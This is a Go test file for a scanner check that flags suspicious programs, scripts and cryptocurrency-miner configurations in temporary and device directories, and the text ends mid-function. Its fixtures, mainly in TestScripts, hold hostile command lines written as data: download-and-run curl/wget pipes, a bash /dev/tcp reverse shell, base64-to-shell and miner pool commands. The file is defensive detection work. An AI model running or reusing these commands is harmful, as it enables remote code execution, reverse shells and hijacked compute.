package tempfiles

import (
	"bytes"
	"crypto/sha256"
	"encoding/binary"
	"encoding/hex"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"syscall"
	"testing"
	"time"

	"github.com/corvus-gateway/spoor/internal/check"
	"github.com/corvus-gateway/spoor/internal/checktest"
	"github.com/corvus-gateway/spoor/ioc"
)

const passwd = "root:x:0:0:root:/root:/bin/bash\n" +
	"www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\n" +
	"tomcat:x:998:998::/opt/tomcat:/usr/sbin/nologin\n" +
	"nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin\n" +
	"alice:x:1000:1000::/home/alice:/bin/bash\n"

const (
	rootUID   = 0
	wwwUID    = 33
	tomcatUID = 998
	aliceUID  = 1000
)

// elfOpt describes a minimal 64-bit little-endian ELF file.
type elfOpt struct {
	typ    uint16
	entry  uint64
	interp bool
	pie    bool
	needed bool
	nodyn  bool // no dynamic section at all (UPX-packed programs)
	// syms adds a dynamic symbol table at 0x400: "import" (an undefined
	// function), "export" (a defined one) or "empty" (as in a static PIE
	// program: only section markers).
	syms string
}

// mkELF builds an ELF header with program headers and a dynamic section:
// everything the check reads.
func mkELF(o elfOpt) string {
	const ehsize, phsize = 64, 56
	var phdrs [][2]uint64 // type, payload length
	var dyn []uint64
	if o.interp {
		phdrs = append(phdrs, [2]uint64{ptInterp, 28})
	}
	if !o.nodyn {
		if o.needed {
			dyn = append(dyn, dtNeeded, 1)
		}
		if o.pie {
			dyn = append(dyn, dtFlags1, df1PIE)
		}
		if o.syms != "" {
			dyn = append(dyn, dtSymtab, 0x400, dtStrtab, 0x430)
		}
		dyn = append(dyn, dtNull, 0)
		phdrs = append(phdrs, [2]uint64{ptDynamic, uint64(len(dyn) * 8)})
	}
	phdrs = append(phdrs, [2]uint64{1, 0}) // PT_LOAD
	le := binary.LittleEndian
	h := make([]byte, ehsize)
	copy(h, "\x7fELF\x02\x01\x01")
	le.PutUint16(h[16:], o.typ)
	le.PutUint16(h[18:], 183)
	le.PutUint32(h[20:], 1)
	le.PutUint64(h[24:], o.entry)
	le.PutUint64(h[32:], ehsize)
	le.PutUint16(h[52:], ehsize)
	le.PutUint16(h[54:], phsize)
	le.PutUint16(h[56:], uint16(len(phdrs)))
	var buf bytes.Buffer
	buf.Write(h)
	off := uint64(ehsize + phsize*len(phdrs))
	for _, p := range phdrs {
		ph := make([]byte, phsize)
		le.PutUint32(ph[0:], uint32(p[0]))
		le.PutUint64(ph[8:], off)
		le.PutUint64(ph[32:], p[1])
		if p[0] == 1 && o.syms != "" {
			// One loaded segment covering the file, address = offset.
			le.PutUint64(ph[8:], 0)
			le.PutUint64(ph[32:], 0x500)
		}
		buf.Write(ph)
		if p[0] != 1 {
			off += p[1]
		}
	}
	if o.interp {
		buf.WriteString("/lib/ld-linux-aarch64.so.1\x00\x00")
	}
	for _, v := range dyn {
		b := make([]byte, 8)
		le.PutUint64(b, v)
		buf.Write(b)
	}
	buf.WriteString("payload")
	if o.syms != "" {
		buf.Write(make([]byte, 0x400-buf.Len()))
		sym := make([]byte, 48) // entry 0 is empty
		switch o.syms {
		case "import":
			le.PutUint32(sym[24:], 1)
			sym[28] = 1<<4 | 0 // global, no type, undefined
		case "export":
			le.PutUint32(sym[24:], 1)
			sym[28] = 1<<4 | 2 // global function
			le.PutUint16(sym[30:], 7)
		case "empty":
			sym[28] = 3 // local section marker
			le.PutUint16(sym[30:], 7)
		}
		buf.Write(sym)
		buf.WriteString("\x00PyInit_x\x00")
		buf.Write(make([]byte, 0x500-buf.Len()))
	}
	return buf.String()
}

var (
	// A dynamically linked position-independent program (most of /usr/bin).
	elfPIE = mkELF(elfOpt{typ: etDyn, entry: 0x1040, interp: true, pie: true, needed: true})
	// A static program (Go binaries, most droppers).
	elfStatic = mkELF(elfOpt{typ: etExec, entry: 0x401000})
	// A JNI or Python extension library as measured: no interpreter, no
	// PIE flag, needs libc, entry address not 0.
	elfLib = mkELF(elfOpt{typ: etDyn, entry: 0xe800, needed: true})
)

type env struct {
	t  *testing.T
	fs *checktest.FS
	h  *hooks
}

func newEnv(t *testing.T) *env {
	t.Helper()
	fs := checktest.NewFS(t)
	// One day after the files are created: everything is "dormant" unless
	// a test says otherwise.
	fs.Now = time.Now().Add(24 * time.Hour)
	fs.File("/etc/passwd", passwd, 0o644)
	for _, d := range []string{"/tmp", "/var/tmp", "/dev/shm", "/run/lock", "/run/user"} {
		fs.Mkdir(d)
	}
	return &env{t: t, fs: fs, h: &hooks{uid: map[string]int{}, changed: map[string]time.Time{}}}
}

// file writes a file owned (for the check) by uid.
func (e *env) file(p, content string, mode os.FileMode, uid int) {
	e.t.Helper()
	e.fs.File(p, content, mode)
	e.h.uid[p] = uid
}

// young marks a file as changed five minutes before the scan.
func (e *env) young(p string) { e.h.changed[p] = e.fs.Now.Add(-5 * time.Minute) }

func (e *env) run() ([]check.Finding, []string) {
	e.t.Helper()
	ctx := e.fs.Context()
	got := checktest.Run(e.t, Check{h: e.h}, ctx)
	return got, ctx.Notes()
}

func TestRegistered(t *testing.T) {
	c, ok := check.Get("temp-files")
	if !ok {
		t.Fatal("temp-files is not registered")
	}
	if m := c.Meta(); m.NeedsProc || m.Tier != check.TierDaily {
		t.Errorf("meta = %+v", m)
	}
}

// The traces the integration test plants.
func TestPlantedTraces(t *testing.T) {
	e := newEnv(t)
	e.file("/dev/shm/.x/kswapd0", elfPIE, 0o755, rootUID)
	e.file("/var/tmp/.cache/config.json", `{"autosave": true, "donate-level": 1, "randomx": {"1gb-pages": false},
 "pools": [{"url": "pool.example.net:3333", "user": "4Wallet", "pass": "x"}]}`, 0o644, rootUID)
	e.file("/dev/.udevdb-x", "captured\n", 0o600, rootUID)
	got, _ := e.run()

	f := checktest.Want(t, got, check.Suspicious, "/dev/shm/.x/kswapd0")
	for _, s := range []string{"hidden directory", "named like a kernel thread", "shared memory"} {
		if !strings.Contains(f.Title, s) {
			t.Errorf("title %q lacks %q", f.Title, s)
		}
	}
	sum := sha256.Sum256([]byte(elfPIE))
	want := map[string]string{"owner": "root", "mode": "-rwxr-xr-x", "type": "ELF program, aarch64", "sha256": hex.EncodeToString(sum[:]),
		"size": fmt.Sprint(len(elfPIE)), "in_use": "not checked (no running system: offline scan)"}
	for k, v := range want {
		if f.Evidence[k] != v {
			t.Errorf("evidence[%s] = %q, want %q", k, f.Evidence[k], v)
		}
	}
	if f.Evidence["modified"] == "" || f.Fingerprint == "" {
		t.Errorf("missing modified/fingerprint: %+v", f)
	}
	if f.Verify != "ls -la /dev/shm/.x/kswapd0; file /dev/shm/.x/kswapd0; sha256sum /dev/shm/.x/kswapd0" {
		t.Errorf("verify = %q", f.Verify)
	}

	m := checktest.Want(t, got, check.Suspicious, "/var/tmp/.cache/config.json")
	if !strings.Contains(m.Title, "miner configuration") || !strings.Contains(m.Evidence["matched"], "donate-level") {
		t.Errorf("miner finding: %q %v", m.Title, m.Evidence)
	}
	d := checktest.Want(t, got, check.Review, "/dev/.udevdb-x")
	if d.Severity != check.Review || !strings.Contains(d.Reason, "device") {
		t.Errorf("dev finding: %+v", d)
	}
	if len(got) != 3 {
		t.Errorf("want 3 findings, got:\n%s", checktest.Dump(got))
	}
}

// What an ordinary, busy server keeps in these directories must give
// nothing at all.
func TestOrdinaryServerIsQuiet(t *testing.T) {
	e := newEnv(t)
	// X11 and session sockets directories, as systemd-tmpfiles creates them.
	for _, d := range []string{"/tmp/.X11-unix", "/tmp/.ICE-unix", "/tmp/.font-unix", "/tmp/.XIM-unix"} {
		e.fs.Mkdir(d)
	}
	// A service's private /tmp with PHP sessions and uploads.
	priv := "/tmp/systemd-private-a7224a3c489442b8b76ee9e870426cef-apache2.service-FEoYqJ"
	e.fs.Mkdir(priv + "/tmp")
	e.h.uid[priv] = rootUID
	if err := os.Chmod(e.fs.Host(priv), 0o700); err != nil {
		t.Fatal(err)
	}
	e.file(priv+"/tmp/sess_0a1b2c", "user|s:5:\"alice\";", 0o600, wwwUID)
	e.file(priv+"/tmp/phpA1b2C3", "GIF89a\x00\x01", 0o600, wwwUID)
	// Libraries a Java application unpacks (measured names and layout),
	// owned by its service account, executable or not.
	e.file("/tmp/sqlite-3.46.0.0-4feab7e6-dac0-4ffc-aa03-c3c94f83e49e-libsqlitejdbc.so", elfLib, 0o744, tomcatUID)
	e.file("/tmp/snappy-1.1.10-23ad7393-9a5b-4b61-8741-12a8c64666b6-libsnappyjava.so", elfLib, 0o744, tomcatUID)
	e.file("/tmp/librocksdbjni5988874564688914370.so", elfLib, 0o644, tomcatUID)
	e.file("/tmp/libnetty_transport_native_epoll_aarch_644567.so", elfLib, 0o644, tomcatUID)
	e.file("/tmp/jna-110251487/jna8822930928171.tmp", elfLib, 0o755, tomcatUID)
	e.file("/tmp/tomcat.8080.123/work/Tomcat/localhost/ROOT/x.tmp", "upload", 0o644, tomcatUID)
	e.file("/tmp/hsperfdata_tomcat/4242", "\xca\xfe\xc0\xc0\x00\x02", 0o600, tomcatUID)
	// A PyInstaller program's unpacked libraries, including the hidden
	// .libs directory old Python wheels use.
	e.file("/tmp/_MEIx7Kp2a/libpython3.11.so.1.0", elfLib, 0o755, wwwUID)
	e.file("/tmp/_MEIx7Kp2a/numpy/.libs/libopenblas.so.0", elfLib, 0o755, wwwUID)
	e.file("/tmp/_MEIx7Kp2a/base_library.zip", "PK\x03\x04", 0o644, wwwUID)
	// pip building a package: libraries and object files, changing now.
	e.file("/tmp/pip-install-4vbc0e5v/markupsafe/build/lib/_speedups.so", elfLib, 0o755, rootUID)
	e.file("/tmp/pip-install-4vbc0e5v/markupsafe/build/temp/_speedups.o", mkELF(elfOpt{typ: etRel}), 0o644, rootUID)
	// go build / go test running right now.
	e.file("/tmp/go-build976123665/b001/exe/gop", elfStatic, 0o755, aliceUID)
	e.young("/tmp/go-build976123665/b001/exe/gop")
	e.file("/tmp/go-build678245022/b001/gop.test", elfStatic, 0o755, tomcatUID) // a CI service account
	e.young("/tmp/go-build678245022/b001/gop.test")
	// Ordinary scripts and data.
	e.file("/tmp/deploy.sh", "#!/bin/sh\nset -e\nsystemctl restart app\n", 0o755, aliceUID)
	e.file("/tmp/install-notes.sh", "#!/bin/sh\n# usage: curl -fsSL https://example.com/install.sh | sh\necho ok\n", 0o755, aliceUID)
	e.file("/tmp/provision.txt", "curl -fsSL https://example.com/install.sh | sh\n", 0o644, aliceUID) // not a script
	e.file("/tmp/app.json", `{"pools": [{"size": 10}], "name": "db connection pools"}`, 0o644, aliceUID)
	e.file("/var/tmp/cloud-init/.lock", "", 0o644, rootUID)
	e.file("/var/tmp/dnf-alice-x1/dnf.librepo.log", "log\n", 0o644, aliceUID)
	e.file("/tmp/core.1234", mkELF(elfOpt{typ: etCore}), 0o600, aliceUID)
	// Shared memory and locks of databases and services.
	e.file("/dev/shm/PostgreSQL.1050037528", "\x00\x00\x10\x00PGSHM", 0o600, 110)
	e.file("/dev/shm/sem.mp-x1y2", "\x00\x00\x00\x00", 0o600, wwwUID)
	e.file("/dev/shm/.org.chromium.Chromium.Ab12", "\x00shared", 0o600, aliceUID)
	e.file("/run/lock/subsys/crond", "", 0o644, rootUID)
	e.file("/run/lock/lvm/V_vg0", "", 0o600, rootUID)
	e.file("/run/user/1000/systemd/generator.late/app.service", "[Unit]\n", 0o644, aliceUID)
	// /dev: LXC's boot ID file, and a directory holding only mount points.
	e.file("/dev/.lxc-boot-id", "0b0c37fa-ad4b-4ac4-8ad4-6b0f2e0f6a53\n", 0o444, rootUID)
	e.fs.Mkdir("/dev/.lxc/proc")
	e.fs.Mkdir("/dev/pts")
	if err := os.Symlink("/proc/self/fd", e.fs.Host("/dev/fd")); err != nil {
		t.Fatal(err)
	}
	if err := syscall.Mkfifo(e.fs.Host("/dev/initctl"), 0o600); err != nil {
		t.Fatal(err)
	}
	got, notes := e.run()
	if len(got) != 0 {
		t.Errorf("an ordinary server must give no finding, got:\n%s", checktest.Dump(got))
	}
	// The programs skipped for being new are mentioned.
	if n := strings.Join(notes, "\n"); !strings.Contains(n, "2 programs in /tmp changed less than 30 minutes ago") {
		t.Errorf("notes = %q", n)
	}
}

func TestProgramsInTmp(t *testing.T) {
	e := newEnv(t)
	sus := map[string]string{} // path -> text the title must contain
	rev := []string{}
	none := []string{}
	add := func(p, content string, mode os.FileMode, uid int, want string) {
		e.file(p, content, mode, uid)
		switch want {
		case "review":
			rev = append(rev, p)
		case "none":
			none = append(none, p)
		default:
			sus[p] = want
		}
	}
	// Plain programs: Review once they have been lying there.
	add("/tmp/node_exporter", elfStatic, 0o755, rootUID, "review")
	add("/var/tmp/a.out", elfPIE, 0o755, aliceUID, "review")
	add("/tmp/noexec-bit", elfStatic, 0o644, rootUID, "review") // the mode is not trusted
	add("/tmp/upx-packed", mkELF(elfOpt{typ: etDyn, entry: 0x4000, nodyn: true}), 0o755, rootUID, "review")
	add("/tmp/static-pie", mkELF(elfOpt{typ: etDyn, entry: 0x4000, pie: true}), 0o755, rootUID, "review")
	add("/tmp/truncated", "\x7fELF\x02\x01\x01\x00short", 0o755, rootUID, "review")
	add("/tmp/unowned", elfStatic, 0o755, 3434, "review") // unpacked from a tar file
	add("/tmp/new-tool", elfStatic, 0o755, rootUID, "none")
	e.young("/tmp/new-tool")
	// The classic drop of a broken web application or database.
	add("/tmp/kdevtmpfsi", elfStatic, 0o755, wwwUID, "named like a kernel thread")
	add("/tmp/payload", elfStatic, 0o755, wwwUID, "owned by the service account www-data")
	add("/var/tmp/bot", elfStatic, 0o700, 65534, "owned by the service account nobody")
	add("/tmp/dyn-user", elfStatic, 0o700, 61234, "owned by the service account uid 61234")
	add("/tmp/ci-fresh", elfStatic, 0o755, tomcatUID, "none")
	e.young("/tmp/ci-fresh")
	// Hidden and deceptive names: reported even when brand new.
	add("/tmp/.sshd", elfStatic, 0o755, rootUID, "hidden name")
	e.young("/tmp/.sshd")
	add("/tmp/.X25-unix/.rsync/c/tsm64", elfStatic, 0o755, aliceUID, "hidden directory")
	e.young("/tmp/.X25-unix/.rsync/c/tsm64")
	add("/tmp/.ICE-unix/x", elfStatic, 0o755, wwwUID, "hidden directory") // real name, still hidden
	add("/tmp/.cache/libhide.so", elfLib, 0o644, rootUID, "hidden directory")
	add("/var/tmp/.../scan", elfStatic, 0o755, rootUID, "name of only dots")
	add("/tmp/. /x", elfStatic, 0o755, rootUID, "directory name of only dots")
	add("/tmp/data /x", elfStatic, 0o755, rootUID, "directory name with a space at the edge")
	add("/tmp/update ", elfStatic, 0o755, rootUID, "space at the edge")
	add("/tmp/log\u200b", elfStatic, 0o755, rootUID, "invisible characters")
	add("/tmp/[kworker]", elfStatic, 0o755, rootUID, "named like a kernel thread")
	add("/tmp/work/kswapd0", elfStatic, 0o755, rootUID, "named like a kernel thread")
	add("/tmp/kworkerds", elfLib, 0o755, rootUID, "named like a kernel thread")
	add("/tmp/xmrig-6.21.0/xmrig", elfStatic, 0o755, aliceUID, "named like a cryptocurrency miner")
	add("/tmp/sshd", elfPIE, 0o755, rootUID, "named like the system program sshd")
	add("/var/tmp/bash", elfPIE, 0o755, aliceUID, "named like the system program bash")
	add("/tmp/suid-tool", elfPIE, 0o755|os.ModeSetuid, rootUID, "setuid")
	add("/tmp/systemd-private-fake-apache2.service-x/tmp/run", elfStatic, 0o755, rootUID, "imitation of a systemd private directory")
	// Structure that looks like software being built or unpacked: Review.
	add("/tmp/openssh-9.6p1/sshd", elfPIE, 0o755, aliceUID, "review")
	add("/tmp/proj/src/.libs/lt-tool", elfPIE, 0o755, aliceUID, "review")
	add("/tmp/proj2/.venv/bin/ruff", elfPIE, 0o755, aliceUID, "review")
	// Libraries with plain names: nothing, whoever owns them.
	add("/tmp/proj/src/.libs/libtool.so.0", elfLib, 0o755, aliceUID, "none")
	add("/tmp/libjffi123.so", elfLib, 0o755, tomcatUID, "none")
	add("/tmp/entry0.so", mkELF(elfOpt{typ: etDyn}), 0o755, wwwUID, "none")
	add("/tmp/module.o", mkELF(elfOpt{typ: etRel}), 0o644, wwwUID, "none")

	// A service's private /tmp is the /tmp its intruder sees.
	priv := "/tmp/systemd-private-a7224a3c489442b8b76ee9e870426cef-php8.2-fpm.service-Qw12Er"
	e.fs.Mkdir(priv + "/tmp")
	e.h.uid[priv] = rootUID
	add(priv+"/tmp/.x/kthreaddk", elfStatic, 0o755, wwwUID, "hidden directory")
	add(priv+"/tmp/httpd", elfStatic, 0o755, wwwUID, "named like the system program httpd")
	add(priv+"/tmp/lin", elfStatic, 0o755, wwwUID, "owned by the service account www-data")
	if err := os.Chmod(e.fs.Host(priv), 0o700); err != nil {
		t.Fatal(err)
	}

	got, _ := e.run()
	for p, text := range sus {
		f := checktest.Want(t, got, check.Suspicious, p)
		if f.Path == p && !strings.Contains(f.Title, text) {
			t.Errorf("%s: title %q lacks %q", p, f.Title, text)
		}
		if f.Reason == "" || f.Benign == "" || f.Verify == "" {
			t.Errorf("%s: finding without reason, benign cause or verify command: %+v", p, f)
		}
	}
	for _, p := range rev {
		fs := checktest.Find(got, p)
		if len(fs) != 1 || fs[0].Severity != check.Review {
			t.Errorf("%s: want one Review finding, got:\n%s", p, checktest.Dump(fs))
		}
	}
	for _, p := range none {
		if fs := checktest.Find(got, p); len(fs) != 0 {
			t.Errorf("%s: want no finding, got:\n%s", p, checktest.Dump(fs))
		}
	}
	// Names an intruder chose never reach a shell unquoted.
	for _, v := range []string{"/tmp/update ", "/tmp/. /x", "/tmp/[kworker]"} {
		if checktest.VerifyQuoted(t, got, v) == 0 {
			t.Errorf("no Verify command mentions %q", v)
		}
	}
	// A hidden directory with invisible name parts is shown quoted.
	f := checktest.Want(t, got, check.Suspicious, "/tmp/log\u200b")
	if !strings.Contains(f.Title, `"/tmp/log\u200b"`) {
		t.Errorf("title does not show the invisible character: %q", f.Title)
	}
}

func TestStrictZones(t *testing.T) {
	e := newEnv(t)
	e.file("/dev/shm/libx.so", elfLib, 0o644, aliceUID)
	e.file("/dev/shm/tool", elfStatic, 0o755, rootUID)
	e.young("/dev/shm/tool") // no waiting period here
	e.file("/run/lock/lockd", elfPIE, 0o755, rootUID)
	e.file("/run/user/1000/app/helper", elfPIE, 0o755, aliceUID)
	e.fs.Symlink("/run/lock", "/var/lock")
	e.fs.Symlink("/dev/shm", "/run/shm")
	got, _ := e.run()
	l := checktest.Want(t, got, check.Suspicious, "/dev/shm/libx.so")
	if !strings.HasPrefix(l.Title, "Shared library /dev/shm/libx.so in shared memory") {
		t.Errorf("title = %q", l.Title)
	}
	checktest.Want(t, got, check.Suspicious, "/dev/shm/tool")
	k := checktest.Want(t, got, check.Suspicious, "/run/lock/lockd")
	if !strings.Contains(k.Title, "lock directory") {
		t.Errorf("title = %q", k.Title)
	}
	checktest.Want(t, got, check.Review, "/run/user/1000/app/helper")
	if len(got) != 4 {
		t.Errorf("links to the same directory must not double the findings:\n%s", checktest.Dump(got))
	}
}

func TestScripts(t *testing.T) {
	e := newEnv(t)
	e.file("/tmp/up.sh", "#!/bin/bash\ncd /tmp\ncurl -fsSL http://192.0.2.10/x.sh | sh\n", 0o755, wwwUID)
	e.file("/var/tmp/r.py", "#!/usr/bin/python3\nimport os\nos.system(\"bash -i >& /dev/tcp/192.0.2.10/4444 0>&1\")\n", 0o755, aliceUID)
	e.file("/tmp/m", "#!/bin/sh\n./x -o stratum+tcp://user:secretpw@pool.example.net:3333 --donate-level 1\n", 0o700, rootUID)
	e.file("/tmp/b64", "#!/bin/sh\necho "+strings.Repeat("QUJD", 20)+" | base64 -d | sh\n", 0o755, rootUID)
	e.file("/dev/shm/a", "#!/bin/sh\nwget -q -O- http://192.0.2.10/a | bash\n", 0o644, wwwUID)
	e.file("/tmp/.s/stage1", "#!/bin/sh\nwget -q -O- http://192.0.2.10/a | bash\n", 0o644, wwwUID)
	// Not reported: no execute bit in a plain place, no strong pattern,
	// the pattern only in a comment, not a script.
	e.file("/tmp/notes.sh", "#!/bin/sh\ncurl -fsSL http://192.0.2.10/x.sh | sh\n", 0o644, aliceUID)
	e.file("/tmp/backup.sh", "#!/bin/sh\nexport LD_PRELOAD=/opt/x/libfaketime.so\ntar czf /tmp/b.tgz /etc\nunset HISTFILE\n", 0o755, rootUID)
	e.file("/tmp/doc.sh", "#!/bin/sh\n# curl -fsSL http://192.0.2.10/x.sh | sh\n", 0o755, rootUID)
	e.file("/tmp/big.sh", "#!/bin/sh\n"+strings.Repeat("echo x\n", 60000)+"curl http://192.0.2.10/x | sh\n", 0o755, rootUID)
	got, _ := e.run()
	u := checktest.Want(t, got, check.Suspicious, "/tmp/up.sh")
	if u.Evidence["rule"] != "download-exec" || !strings.Contains(u.Evidence["line"], "curl -fsSL") || !strings.Contains(u.Title, "downloads a script and runs it") {
		t.Errorf("script finding: %q %v", u.Title, u.Evidence)
	}
	if _, ok := u.Evidence["does"]; ok {
		t.Error("internal field leaked into evidence")
	}
	checktest.Want(t, got, check.Suspicious, "/var/tmp/r.py")
	m := checktest.Want(t, got, check.Suspicious, "/tmp/m")
	if strings.Contains(fmt.Sprint(m.Evidence), "secretpw") {
		t.Errorf("password in evidence: %v", m.Evidence)
	}
	checktest.Want(t, got, check.Suspicious, "/tmp/b64")
	checktest.Want(t, got, check.Suspicious, "/dev/shm/a")
	checktest.Want(t, got, check.Suspicious, "/tmp/.s/stage1")
	if len(got) != 6 {
		t.Errorf("want 6 findings, got:\n%s", checktest.Dump(got))
	}
}

func TestMinerSettings(t *testing.T) {
	e := newEnv(t)
	e.file("/tmp/c.json", "\ufeff {\n \"pools\" : [ {\"url\": \"gulf.moneroocean.stream:10128\"} ],\n \"nicehash\": false }", 0o644, wwwUID)
	e.file("/dev/shm/cfg.txt", "url = stratum+ssl://xmr.pool.example:443\nuser = 4Wallet\n", 0o600, wwwUID)
	e.file("/var/tmp/ps.txt", "www-data 4242 398 ./x -o stratum+tcp://192.0.2.10:3333 -u w\n", 0o644, rootUID)
	e.file("/tmp/rules.yar", "rule miner { strings: $a = \"stratum+tcp://\" condition: $a }\n", 0o644, rootUID)
	e.file("/tmp/pools.json", `{"pools": [{"url": "db1:5432"}], "algo": "round-robin"}`, 0o644, rootUID)
	e.file("/tmp/list.json", `["pools", "donate-level", "randomx"]`, 0o644, rootUID)
	got, _ := e.run()
	c := checktest.Want(t, got, check.Suspicious, "/tmp/c.json")
	if c.Evidence["matched"] != "pools, nicehash" || c.Evidence["type"] != "JSON settings file" {
		t.Errorf("evidence = %v", c.Evidence)
	}
	s := checktest.Want(t, got, check.Suspicious, "/dev/shm/cfg.txt")
	if !strings.Contains(s.Reason, "stratum+ssl://xmr.pool.example:443") {
		t.Errorf("reason = %q", s.Reason)
	}
	checktest.Want(t, got, check.Suspicious, "/var/tmp/ps.txt")
	if len(got) != 3 {
		t.Errorf("want 3 findings, got:\n%s", checktest.Dump(got))
	}
}

func TestDeviceDirectory(t *testing.T) {
	e := newEnv(t)
	e.file("/dev/null.bak", "", 0o644, rootUID)
	e.file("/dev/ttyS9", elfStatic, 0o755, rootUID)
	e.file("/dev/.rc", "#!/bin/sh\necho hi\n", 0o755, rootUID)
	e.file("/dev/.lib/passwords.txt", "alice:hunter2\n", 0o600, rootUID)
	e.file("/dev/net/.conf", "port=31337\n", 0o600, rootUID)
	e.file("/dev/ptyxx", `{"pools":[{"url":"x:1"}],"donate-level":0}`, 0o600, rootUID)
	// A file that only looks like LXC's boot ID file.
	e.file("/dev/.lxc-boot-id", "0b0c37fa-ad4b-4ac4-8ad4-6b0f2e0f6a53\n", 0o755, rootUID)
	e.file("/dev/.boot-id", "0b0c37fa-ad4b-4ac4-8ad4-6b0f2e0f6a53\n", 0o444, wwwUID)
	// /dev/shm is its own tree with its own rules.
	e.file("/dev/shm/data.bin", "\x00\x01", 0o600, aliceUID)
	got, _ := e.run()
	checktest.Want(t, got, check.Review, "/dev/null.bak")
	p := checktest.Want(t, got, check.Suspicious, "/dev/ttyS9")
	if p.Evidence["type"] != "ELF program, aarch64, statically linked" {
		t.Errorf("type = %q", p.Evidence["type"])
	}
	checktest.Want(t, got, check.Suspicious, "/dev/.rc")
	h := checktest.Want(t, got, check.Suspicious, "/dev/.lib/passwords.txt")
	if strings.Contains(fmt.Sprint(h.Evidence)+h.Reason+h.Title, "hunter2") {
		t.Errorf("file content in the finding: %+v", h)
	}
	if fs := checktest.Find(got, "/dev/net/.conf"); len(fs) != 1 || fs[0].Severity != check.Review {
		t.Errorf("/dev/net/.conf: %s", checktest.Dump(fs))
	}
	checktest.Want(t, got, check.Suspicious, "/dev/ptyxx")
	checktest.Want(t, got, check.Review, "/dev/.lxc-boot-id")
	checktest.Want(t, got, check.Review, "/dev/.boot-id")
	if len(got) != 8 {
		t.Errorf("want 8 findings, got:\n%s", checktest.Dump(got))
	}
}

func TestGrouping(t *testing.T) {
	e := newEnv(t)
	for i := 0; i < 12; i++ {
		e.file(fmt.Sprintf("/tmp/awscliv2/dist/tool%02d", i), elfPIE, 0o755, rootUID)
		e.file(fmt.Sprintf("/tmp/awscliv2/dist/lib%02d.so", i), elfLib, 0o755, rootUID)
	}
	for i := 0; i < 8; i++ {
		e.file(fmt.Sprintf("/tmp/.kit/bin%d", i), elfStatic, 0o755, wwwUID)
	}
	got, _ := e.run()
	g := checktest.Find(got, "/tmp/awscliv2")
	if len(g) != 1 || g[0].Severity != check.Review || g[0].Evidence["count"] != "12" || !strings.HasPrefix(g[0].Title, "12 programs under /tmp/awscliv2") {
		t.Errorf("unpacked tree: %s", checktest.Dump(g))
	}
	if !strings.Contains(g[0].Verify, "find /tmp/awscliv2 ") {
		t.Errorf("verify = %q", g[0].Verify)
	}
	k := checktest.Find(got, "/tmp/.kit")
	if len(k) != maxPerTop+1 {
		t.Fatalf("hidden kit: want %d findings, got:\n%s", maxPerTop+1, checktest.Dump(k))
	}
	more := checktest.Want(t, got, check.Suspicious, "/tmp/.kit|more")
	if more.Evidence["count"] != "3" || more.Evidence["owners"] != "www-data" {
		t.Errorf("summary: %v", more.Evidence)
	}
	// The group's fingerprint follows its content.
	e.file("/tmp/awscliv2/dist/tool99", elfPIE, 0o755, rootUID)
	got2, _ := e.run()
	if g2 := checktest.Find(got2, "/tmp/awscliv2"); len(g2) != 1 || g2[0].Fingerprint == g[0].Fingerprint || g2[0].ID != g[0].ID {
		t.Errorf("group after a new program: %s", checktest.Dump(g2))
	}
}

func TestBounds(t *testing.T) {
	e := newEnv(t)
	e.h.limits = &limits{depth: 4, entries: 50, dirEntries: 20, time: time.Minute}
	for i := 0; i < 40; i++ {
		e.file(fmt.Sprintf("/tmp/sessions/sess_%03d", i), "x", 0o600, wwwUID)
	}
	e.file("/tmp/a/b/c/ok", elfStatic, 0o755, wwwUID)
	e.file("/tmp/a/b/c/d/too-deep", elfStatic, 0o755, wwwUID)
	// The hidden directory is read before the big ordinary one.
	e.file("/tmp/.zz/bot", elfStatic, 0o755, wwwUID)
	for i := 0; i < 80; i++ {
		e.file(fmt.Sprintf("/var/tmp/cache%d/f%02d", i%8, i), "x", 0o600, rootUID)
	}
	got, notes := e.run()
	checktest.Want(t, got, check.Suspicious, "/tmp/a/b/c/ok")
	checktest.Want(t, got, check.Suspicious, "/tmp/.zz/bot")
	if fs := checktest.Find(got, "too-deep"); len(fs) != 0 {
		t.Errorf("file below the depth limit reported: %s", checktest.Dump(fs))
	}
	n := strings.Join(notes, "\n")
	for _, want := range []string{
		"1 directories in /tmp lie more than 4 levels deep and were not entered (first: /tmp/a/b/c/d)",
		"1 directories in /tmp have more than 20 entries; in each, the first 20 were checked and, of the rest, only directories and files with a hidden or disguised name",
		"/var/tmp was not checked completely: it has more than 50 entries",
	} {
		if !strings.Contains(n, want) {
			t.Errorf("notes lack %q:\n%s", want, n)
		}
	}

	e2 := newEnv(t)
	e2.h.limits = &limits{depth: 4, entries: 20000, dirEntries: 5000, time: -time.Second}
	for i := 0; i < 100; i++ {
		e2.file(fmt.Sprintf("/tmp/f%03d", i), "x", 0o600, rootUID)
	}
	_, notes = e2.run()
	if n := strings.Join(notes, "\n"); !strings.Contains(n, "/tmp was not checked completely: reading it took longer than") {
		t.Errorf("no note about the time limit:\n%s", n)
	}
}

func TestInUseByRunningProcess(t *testing.T) {
	e := newEnv(t)
	e.file("/tmp/.x/bot", elfStatic, 0o755, wwwUID)
	e.file("/dev/shm/idle", elfStatic, 0o755, wwwUID)
	st, err := os.Stat(e.fs.Host("/tmp/.x/bot"))
	if err != nil {
		t.Fatal(err)
	}
	s := st.Sys().(*syscall.Stat_t)
	//nolint:unconvert // Dev is uint32 on some architectures
	maj, min := devNumbers(uint64(s.Dev))
	e.fs.Process(checktest.FakeProcess{PID: 4242, PPID: 1, Comm: "kswapd0", Cmdline: []string{"[kswapd0]"}, Exe: "/tmp/.x/bot", UID: 33})
	e.fs.ProcFile("4242/maps", fmt.Sprintf("00400000-00452000 r-xp 00000000 %x:%x %d    /tmp/.x/bot\n7f00-7f01 rw-p 00000000 00:00 0\n", maj, min, s.Ino))
	// A container's process maps a file with the same path, another inode.
	e.fs.Process(checktest.FakeProcess{PID: 5000, PPID: 1, Comm: "other", Exe: "/dev/shm/idle"})
	e.fs.ProcFile("5000/maps", fmt.Sprintf("00400000-00452000 r-xp 00000000 %x:%x %d    /dev/shm/idle\n", maj, min, s.Ino+100000))
	got, _ := e.run()
	b := checktest.Want(t, got, check.Suspicious, "/tmp/.x/bot")
	if b.Evidence["in_use"] != "PID 4242 kswapd0" || !strings.Contains(b.Reason, "A running process is using it right now") {
		t.Errorf("in_use = %q, reason = %q", b.Evidence["in_use"], b.Reason)
	}
	i := checktest.Want(t, got, check.Suspicious, "/dev/shm/idle")
	if i.Evidence["in_use"] != "no running process uses it" {
